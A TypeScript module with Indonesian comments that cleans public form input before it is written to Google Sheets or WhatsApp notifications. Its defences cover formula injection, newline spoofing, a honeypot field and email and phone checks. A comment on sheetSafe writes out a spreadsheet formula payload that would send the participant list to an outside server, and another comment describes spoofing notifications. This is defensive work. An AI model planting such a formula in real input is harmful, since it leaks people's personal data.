/**
 * Pembersihan nilai yang datang dari formulir publik (lead & pendaftaran
 * bootcamp), sebelum dipakai di dua tujuan yang sama-sama membaca teks sebagai
 * perintah, bukan sebagai data.
 *
 * Dikumpulkan di satu berkas tanpa impor Next supaya bisa diuji langsung, dan
 * supaya route berikutnya yang menulis ke Sheet tidak perlu mengingat ulang
 * aturan yang sama.
 */

/**
 * Panjang wajar untuk satu isian form. Bukan aturan bisnis, cuma pagar: tanpa
 * ini satu kiriman berisi ratusan ribu karakter mendarat utuh di spreadsheet
 * dan di pesan WhatsApp panitia, dan tidak ada isian sah yang sepanjang itu.
 */
export const DEFAULT_MAX_LENGTH = 120;

/** Alamat email sah bisa panjang; 254 adalah batas dari RFC 5321. */
export const EMAIL_MAX_LENGTH = 254;

/**
 * Bentuk alamat email yang diterima setiap formulir di app ini.
 *
 * Dikumpulkan di sini karena sebelumnya ditulis ulang di EMPAT tempat dengan
 * dua pola yang berbeda: checkout, tombol beli, formulir konsultasi STS, dan
 * penukaran hadiah bootcamp. Bedanya halus dan justru itu masalahnya, karena
 * dua di antaranya adalah sisi klien dan sisi server dari satu formulir yang
 * sama: pola yang lebih longgar di server berarti tombol belinya menolak
 * alamat yang sebenarnya diterima, atau sebaliknya.
 *
 * Yang dipakai adalah pola paling ketat dari keempatnya, yang meminta ekor
 * domain minimal dua huruf. Tidak ada TLD satu huruf, jadi tidak ada alamat
 * sah yang hilang karenanya.
 *
 * Sengaja tidak mencoba menegakkan RFC 5322: validasi email yang benar-benar
 * lengkap tidak mungkin lewat regex, dan yang menentukan alamatnya sungguhan
 * atau bukan tetap email yang dikirim ke sana.
 */
export const EMAIL_PATTERN = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;

/** Apakah `value` berbentuk alamat email. Dipangkas dulu di pemanggil. */
export function isEmail(value: string): boolean {
  return EMAIL_PATTERN.test(value);
}

/**
 * Nilai form yang sudah dipangkas dan dibatasi panjangnya, atau string kosong
 * kalau yang datang bukan teks.
 */
export function readField(value: unknown, maxLength: number = DEFAULT_MAX_LENGTH): string {
  if (typeof value !== 'string') return '';
  return value.trim().slice(0, maxLength);
}

/**
 * Nama isian jebakan di formulir publik.
 *
 * Isiannya disembunyikan dari manusia (di luar layar, tanpa tab, tanpa
 * autocomplete), jadi yang mengisinya hampir pasti bot yang mengisi setiap
 * input yang ditemuinya. Namanya sengaja terdengar wajar supaya bot tidak
 * melewatinya.
 */
export const ISIAN_JEBAKAN = 'situs';

/**
 * Apakah kiriman ini mengisi isian jebakan. Pemanggil membalas sukses tanpa
 * menulis apa pun, supaya bot tidak belajar bahwa kirimannya ditolak.
 */
export function kenaJebakan(body: Record<string, unknown>): boolean {
  const nilai = body[ISIAN_JEBAKAN];
  return typeof nilai === 'string' && nilai.trim() !== '';
}

/** Karakter pembuka yang membuat Sheets memperlakukan isi sel sebagai rumus. */
const FORMULA_STARTERS = new Set(['=', '+', '-', '@']);

/**
 * Nilai yang aman ditulis ke Google Sheets lewat webhook Apps Script.
 *
 * `appendRow()` dan `setValues()` mengurai sel persis seperti orang yang
 * mengetiknya: sel yang diawali "=", "+", "-", atau "@" jadi rumus. Artinya
 * pengisi form publik bisa menanam `=IMPORTXML("https://.../?d="&JOIN(",",A1:Z200))`
 * di kolom nama, dan seluruh daftar peserta terkirim ke server dia begitu
 * panitia membuka sheet-nya.
 *
 * Tanda kutip tunggal di depan adalah penanda "paksa jadi teks" milik Sheets
 * sendiri, jadi selnya tetap terbaca sama oleh manusia tapi tidak pernah
 * dieksekusi. Membuang karakternya ditolak sebagai alternatif: nomor WhatsApp
 * yang sah memang diawali "+", dan menghapusnya diam-diam merusak data yang
 * benar demi menahan yang jahat.
 *
 * Jalur Sheets API di bootcampSheet.ts tidak butuh ini: seluruh penulisannya
 * memakai `valueInputOption: 'RAW'`, yang memang tidak mengurai rumus.
 */
export function sheetSafe(value: string): string {
  if (!value) return value;
  return FORMULA_STARTERS.has(value[0]) ? `'${value}` : value;
}

/** Sama seperti sheetSafe, untuk seluruh nilai teks dalam satu payload. */
export function sheetSafePayload<T extends Record<string, unknown>>(payload: T): T {
  const out: Record<string, unknown> = {};
  for (const [key, value] of Object.entries(payload)) {
    out[key] = typeof value === 'string' ? sheetSafe(value) : value;
  }
  return out as T;
}

/**
 * Nilai yang aman ditempel ke notifikasi WhatsApp panitia.
 *
 * Notifikasinya berbentuk blok berbaris tetap ("Nama: ...", "WhatsApp: ...")
 * yang dibaca tim sebagai kabar resmi dari sistem. Satu baris baru di dalam
 * isian sudah cukup untuk memalsukan blok kedua, lengkap dengan nomor
 * WhatsApp pengirimnya sendiri, supaya tim menghubungi nomor itu.
 *
 * Yang dinetralkan hanya baris barunya, bukan tanda bintang penebal WhatsApp:
 * nama usaha yang memakai "*" itu ada, dan teks tebal dalam satu baris tidak
 * bisa menyusun blok palsu yang meyakinkan.
 */
export function oneLine(value: string): string {
  return value.replace(/\s+/g, ' ').trim();
}

/**
 * Apakah nomor telepon internasional (kode negara ikut) punya jumlah digit yang
 * masuk akal: 8 sampai 15, batas atas dari E.164.
 *
 * Longgar dengan sengaja, karena form konsultasi menerima nomor dari negara mana
 * pun dan aturan panjang per negara tidak sepadan dirawat di sini. Yang ditahan
 * cuma isian yang jelas tidak bisa dihubungi, seperti "123", yang dulu diterima
 * server dan mendarat di sheet sebagai lead tanpa jalan untuk dihubungi.
 */
export function nomorTeleponWajar(raw: string): boolean {
  const digits = raw.replace(/\D/g, '');
  return digits.length >= 8 && digits.length <= 15;
}
